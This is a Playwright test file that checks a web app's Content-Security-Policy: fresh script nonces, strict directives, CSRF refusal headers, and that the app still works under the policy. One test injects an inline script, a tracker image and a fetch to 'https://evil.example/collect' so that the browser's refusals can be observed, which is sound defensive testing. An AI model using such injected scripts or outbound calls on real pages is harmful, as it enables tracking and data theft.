import type { Page } from '@playwright/test';
import { expect, open, test } from './fixtures';

interface HasHeaders {
  headers: () => Record<string, string>;
}

/**
 * The Content-Security-Policy (`src/lib/csp.ts`, sent by `src/start.ts`) against the production
 * build, on React and on Redact. The `pageErrors` fixture fails any test, in this file and every
 * other, on a CSP violation, so the whole suite also checks that the policy allows what the app
 * does. These tests check that it is enforced and refuses what it should.
 */

function directivesOf(policy: string | undefined): Map<string, string[]> {
  return new Map(
    (policy ?? '')
      .split(';')
      .map((part) => part.trim().split(/\s+/))
      .filter((parts) => parts[0])
      .map(([name = '', ...values]) => [name, values]),
  );
}

function nonceOf(response: HasHeaders | null | undefined): string {
  const scripts = directivesOf(response?.headers()['content-security-policy']).get('script-src');
  const nonce = scripts?.find((value) => value.startsWith("'nonce-"))?.slice(7, -1);
  if (!nonce) throw new Error('no script nonce in the policy');
  return nonce;
}

test('pages enforce the policy with a fresh nonce that every inline script carries', async ({
  page,
}) => {
  const first = await page.goto('/');
  const headers = first?.headers() ?? {};
  expect(headers['content-security-policy-report-only']).toBeUndefined();
  const policy = directivesOf(headers['content-security-policy']);
  expect(policy.get('default-src')).toEqual(["'none'"]);
  expect(policy.get('script-src')).not.toContain("'unsafe-inline'");
  expect(policy.get('script-src')).not.toContain("'unsafe-eval'");
  expect(policy.get('object-src')).toEqual(["'none'"]);
  expect(policy.get('base-uri')).toEqual(["'none'"]);
  expect(policy.get('frame-ancestors')).toEqual(["'none'"]);
  expect(headers['x-content-type-options']).toBe('nosniff');

  const nonce = nonceOf(first);
  const html = (await first?.text()) ?? '';
  const inlineScripts = [...html.matchAll(/<script\b(?![^>]*\bsrc=)([^>]*)>/g)];
  expect(inlineScripts.length).toBeGreaterThan(0);
  for (const [, attributes] of inlineScripts) {
    expect(attributes).toContain(`nonce="${nonce}"`);
  }
  // A new response, a new nonce: an attacker cannot learn one in advance.
  const second = await page.request.get('/');
  expect(nonceOf(second)).not.toBe(nonce);
});

/** Runs `inject` in the page and returns the violations it caused. */
async function violationsFrom(page: Page, inject: () => void): Promise<string[]> {
  await page.evaluate(() => {
    const seen: string[] = [];
    (window as unknown as { __violations: string[] }).__violations = seen;
    document.addEventListener('securitypolicyviolation', (event) =>
      seen.push(event.effectiveDirective),
    );
  });
  await page.evaluate(inject);
  await page.waitForTimeout(200);
  return page.evaluate(() => (window as unknown as { __violations: string[] }).__violations);
}

test('injected scripts, foreign images and foreign connections are refused', async ({
  page,
  pageErrors,
}) => {
  await open(page, '/');
  const violations = await violationsFrom(page, () => {
    const script = document.createElement('script');
    script.textContent = 'window.__injected = true';
    document.body.append(script);
    const handler = document.createElement('img');
    handler.setAttribute('src', 'https://tracker.example/pixel.gif');
    document.body.append(handler);
    void fetch('https://evil.example/collect').catch(() => undefined);
    const style = document.createElement('style');
    style.textContent = 'body { display: none }';
    document.head.append(style);
  });
  expect(await page.evaluate(() => 'injected' in window || '__injected' in window)).toBe(false);
  expect(violations).toEqual(
    expect.arrayContaining(['script-src-elem', 'img-src', 'connect-src', 'style-src-elem']),
  );
  await expect(page.locator('body')).toBeVisible();
  // These refusals are the point of the test, not page errors.
  pageErrors.length = 0;
});

test('the app works under the policy: shell, content, editor, media, 404', async ({
  page,
  pageErrors,
}) => {
  // The pageErrors fixture fails this test on any CSP violation along the way.
  await open(page, '/');
  await open(page, '/content');
  const editor = await page.locator('main a[href^="/content/ent_"]').first().getAttribute('href');
  expect(editor).toBeTruthy();
  await open(page, editor ?? '');
  await expect(page.getByRole('textbox').first()).toBeVisible();
  await open(page, '/content/new');
  await open(page, '/media');
  await expect(page.locator('main img').first()).toBeVisible();
  await expect
    .poll(() =>
      page
        .locator('main img')
        .first()
        .evaluate((img: HTMLImageElement) => img.naturalWidth),
    )
    .toBeGreaterThan(0);
  for (const path of ['/developer', '/settings', '/activity']) await open(page, path);
  const missing = await page.goto('/no-such-page');
  expect(directivesOf(missing?.headers()['content-security-policy']).get('script-src')).toEqual([
    "'self'",
    `'nonce-${nonceOf(missing)}'`,
  ]);
  await page.locator('html[data-hydrated]').waitFor({ state: 'attached' });
  await expect(page.getByRole('heading').first()).toBeVisible();
  // The browser logs the 404 status itself; that is the page under test, not a violation.
  expect(pageErrors.filter((message) => !message.includes('status of 404'))).toEqual([]);
  pageErrors.length = 0;
});

test('the CSRF refusal carries the security headers too', async ({ page }) => {
  await open(page, '/');
  const call = page.waitForRequest((request) => request.url().includes('/_serverFn/'));
  await page.getByRole('link', { name: 'Content', exact: true }).first().click();
  const url = (await call).url();
  const refused = await page.request.get(url, {
    headers: { 'sec-fetch-site': 'cross-site' },
    failOnStatusCode: false,
  });
  expect(refused.status()).toBe(403);
  expect(refused.headers()['content-security-policy']).toBe(
    "default-src 'none'; base-uri 'none'; frame-ancestors 'none'",
  );
  expect(refused.headers()['x-frame-options']).toBe('DENY');
});
